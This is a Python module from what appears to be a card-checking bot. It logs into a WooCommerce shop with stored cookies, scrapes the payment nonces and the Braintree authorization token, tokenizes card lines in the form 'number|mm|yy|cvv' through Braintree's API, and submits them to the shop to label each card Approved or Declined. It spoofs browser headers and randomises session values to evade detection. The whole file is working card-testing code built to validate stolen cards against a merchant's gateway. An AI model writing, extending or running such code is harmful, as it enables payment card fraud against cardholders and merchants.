import asyncio
import json
import aiohttp
import base64
import re
import time
import uuid
import random
from bs4 import BeautifulSoup
import GlobalVariables
from SupabaseClient import load_bot_settings_from_supabase
from HttpClient import make_request

async def get_new_auth(session):
    """
    Gets fresh authorization tokens for Braintree.
    """
    if not GlobalVariables.BRAINTREE_DOMAIN:
        await load_bot_settings_from_supabase()
        if not GlobalVariables.BRAINTREE_DOMAIN:
            return None, None, "<b>Bot settings (BRAINTREE_DOMAIN) not configured.</b>"

    if not GlobalVariables.WORDPRESS_COOKIES:
        await load_bot_settings_from_supabase()
        if not GlobalVariables.WORDPRESS_COOKIES:
            return None, None, "<b>Bot settings (WORDPRESS_COOKIES) not configured.</b>"

    headers = {
        'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
        'accept-language': 'en-US,en;q=0.9',
        'dnt': '1',
        'priority': 'u=0, i',
        'referer': f'{GlobalVariables.BRAINTREE_DOMAIN}/my-account/payment-methods/',
        'sec-ch-ua': '"Google Chrome";v="137", "Chromium";v="137", "Not/A)Brand";v="24"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
        'sec-fetch-dest': 'document',
        'sec-fetch-mode': 'navigate',
        'sec-fetch-site': 'same-origin',
        'sec-fetch-user': '?1',
        'sec-gpc': '1',
        'upgrade-insecure-requests': '1',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36',
    }
    
    cookies = GlobalVariables.WORDPRESS_COOKIES
    
    try:
        response_text = await make_request(
            session,
            url=f'{GlobalVariables.BRAINTREE_DOMAIN}/my-account/add-payment-method/',
            method="GET",
            headers=headers,
            cookies=cookies
        )
        
        # Debug: Check if response contains expected content
        if "woocommerce-add-payment-method-nonce" not in response_text:
            return None, None, "<b>Error: Payment method page not found or invalid response.</b>"
            
        add_nonce = re.findall('name="woocommerce-add-payment-method-nonce" value="(.*?)"', response_text)
        if not add_nonce:
            return None, None, "<b>Error: Nonce not found in first request response.</b>"

        i0 = response_text.find('wc_braintree_client_token = ["')
        if i0 != -1:
            i1 = response_text.find('"]', i0)
            token = response_text[i0 + 30:i1]
            try:
                decoded_text = base64.b64decode(token).decode('utf-8')
                au = re.findall(r'"authorizationFingerprint":"(.*?)"', decoded_text)
                if not au:
                    return None, None, "<b>Error: Authorization fingerprint not found in first request response.</b>"
                return add_nonce[0], au[0], response_text
            except Exception as e:
                return None, None, f"<b>Error decoding token from first request: {e}</b>"
        else:
            return None, None, "<b>Error: Client token not found in first request response.</b>"

    except Exception as e:
        return None, None, f"<b>Error: Failed to fetch payment page (first request), error: {e}</b>"


async def check_card_braintree(session, cc_line):
    """
    Checks a card using the Braintree gateway.
    This function is used by both the inline button and the manual command.
    """
    start_time = time.time()

    if not GlobalVariables.BRAINTREE_DOMAIN:
        await load_bot_settings_from_supabase()
        if not GlobalVariables.BRAINTREE_DOMAIN:
            return "Declined", cc_line, "<b>Bot settings (BRAINTREE_DOMAIN) not configured.</b>", None, 0.0

    if not GlobalVariables.WORDPRESS_COOKIES:
        await load_bot_settings_from_supabase()
        if not GlobalVariables.WORDPRESS_COOKIES:
            return "Declined", cc_line, "<b>Bot settings (WORDPRESS_COOKIES) not configured.</b>", None, 0.0

    try:
        add_nonce, au, auth_response_info = await get_new_auth(session)
        if not add_nonce or not au:
            delay = round(time.time() - start_time, 2)
            return "Declined", cc_line, f"<b>Initial Authorization Failed. Details: {auth_response_info}</b>", None, delay

        n, mm, yy, cvc = cc_line.strip().split('|')
        if not yy.startswith('20'):
            yy = '20' + yy

        # Generate unique session ID for each card check
        session_id = str(uuid.uuid4())
        
        json_data = {
            'clientSdkMetadata': {
                'source': 'client',
                'integration': 'custom',
                'sessionId': session_id,
            },
            'query': 'mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) {   tokenizeCreditCard(input: $input) {     token     creditCard {       bin       brandCode       last4       cardholderName       expirationMonth      expirationYear      binData {         prepaid         healthcare         debit         durbinRegulated         commercial         payroll         issuingBank         countryOfIssuance         productId       }     }   } }',
            'variables': {
                'input': {
                    'creditCard': {
                        'number': n,
                        'expirationMonth': mm,
                        'expirationYear': yy,
                        'cvv': cvc,
                        'billingAddress': {
                            'postalCode': '10080',
                            'streetAddress': '147 street',
                        },
                    },
                    'options': {
                        'validate': False,
                    },
                },
            },
            'operationName': 'TokenizeCreditCard',
        }

        headers_token = {
            'authorization': f'Bearer {au}',
            'braintree-version': '2018-05-10',
            'content-type': 'application/json',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36'
        }

        response_token_text = await make_request(
            session,
            url='https://payments.braintree-api.com/graphql',
            method="POST",
            headers=headers_token,
            json_data=json_data,
        )
        
        response_token_json = json.loads(response_token_text)
        token = response_token_json['data']['tokenizeCreditCard']['token']

        headers_submit = {
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'accept-language': 'en-US,en;q=0.9',
            'dnt': '1',
            'priority': 'u=0, i',
            'referer': f'{GlobalVariables.BRAINTREE_DOMAIN}/my-account/payment-methods/',
            'sec-ch-ua': '"Google Chrome";v="137", "Chromium";v="137", "Not/A)Brand";v="24"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'document',
            'sec-fetch-mode': 'navigate',
            'sec-fetch-site': 'same-origin',
            'sec-fetch-user': '?1',
            'sec-gpc': '1',
            'upgrade-insecure-requests': '1',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36',
            'content-type': 'application/x-www-form-urlencoded',
        }
        
        # Create unique cookies for each card check to avoid conflicts
        dynamic_cookies = GlobalVariables.WORDPRESS_COOKIES.copy()
        sbjs_session_val = dynamic_cookies.get("sbjs_session", "")
        pgs_match = re.search(r'pgs=(\d+)', sbjs_session_val)
        current_pgs = int(pgs_match.group(1)) if pgs_match else 7
        # Use a random increment to make each session unique
        new_pgs = current_pgs + random.randint(1, 10)
        dynamic_cookies["sbjs_session"] = re.sub(r'pgs=\d+', f'pgs={new_pgs}', sbjs_session_val)

        # Generate unique correlation ID for each card check
        correlation_id = str(uuid.uuid4())[:8]
        
        data = {
            'payment_method': 'braintree_cc',
            'braintree_cc_nonce_key': token,
            'braintree_cc_device_data': f'{{"correlation_id":"{correlation_id}"}}',
            'woocommerce-add-payment-method-nonce': add_nonce,
            '_wp_http_referer': '/my-account/add-payment-method/',
            'woocommerce_add_payment_method': '1',
        }

        final_response_text = await make_request(
            session,
            url=f'{GlobalVariables.BRAINTREE_DOMAIN}/my-account/add-payment-method/',
            method="POST",
            headers=headers_submit,
            data=data,
            cookies=dynamic_cookies
        )
        
        soup = BeautifulSoup(final_response_text, 'html.parser')
        status_result = "Declined"
        message_result = "<b>Could not determine status.</b>"
        
        # Check for rate limiting first - this should be approved, not declined
        error_ul = soup.find('ul', class_='woocommerce-error')
        if error_ul and "You cannot add a new payment method so soon after the previous one. Please wait for 20 seconds." in error_ul.text:
            status_result = "Approved"
            message_result = "<b>Approved - Rate limited</b>"
        
        # Check for other error messages that indicate decline
        elif error_ul:
            status_result = "Declined"
            error_text = error_ul.get_text(strip=True)
            if "card" in error_text.lower() or "payment" in error_text.lower() or "invalid" in error_text.lower():
                message_result = "<b>Declined - Invalid card</b>"
            else:
                message_result = "<b>Declined</b>"
        
        # Condition for Braintree Approve - must be more specific
        elif soup.find('body', class_=lambda x: x and 'woocommerce-payment-methods' in x.split()):
            # Additional check to ensure it's actually a success
            success_div = soup.find('div', class_='woocommerce-message')
            if success_div and ("successfully" in success_div.text.lower() or "added" in success_div.text.lower()):
                status_result = "Approved"
                message_result = "<b>Payment method successfully added.</b>"
            else:
                status_result = "Declined"
                message_result = "<b>Declined - No success confirmation</b>"
        
        # Default decline condition for any other case
        else:
            status_result = "Declined"
            message_result = "<b>Declined - No clear success indicator</b>" 
        
        delay = round(time.time() - start_time, 2)
        return status_result, cc_line, message_result, None, delay

    except aiohttp.ClientError as e:
        delay = round(time.time() - start_time, 2)
        return "Declined", cc_line, f"<b>Gateway Died (Network/HTTP Error): {str(e)}</b>", None, delay 
    except asyncio.TimeoutError as e:
        delay = round(time.time() - start_time, 2)
        return "Declined", cc_line, f"<b>Gateway Died (Timeout): {str(e)}</b>", None, delay
    except json.JSONDecodeError as e:
        delay = round(time.time() - start_time, 2)
        return "Declined", cc_line, f"<b>Gateway Died (Invalid JSON Response): {str(e)}</b>", None, delay 
    except Exception as e:
        delay = round(time.time() - start_time, 2)
        return "Declined", cc_line, f"<b>Gateway Died Unexpectedly: {str(e)}</b>", None, delay 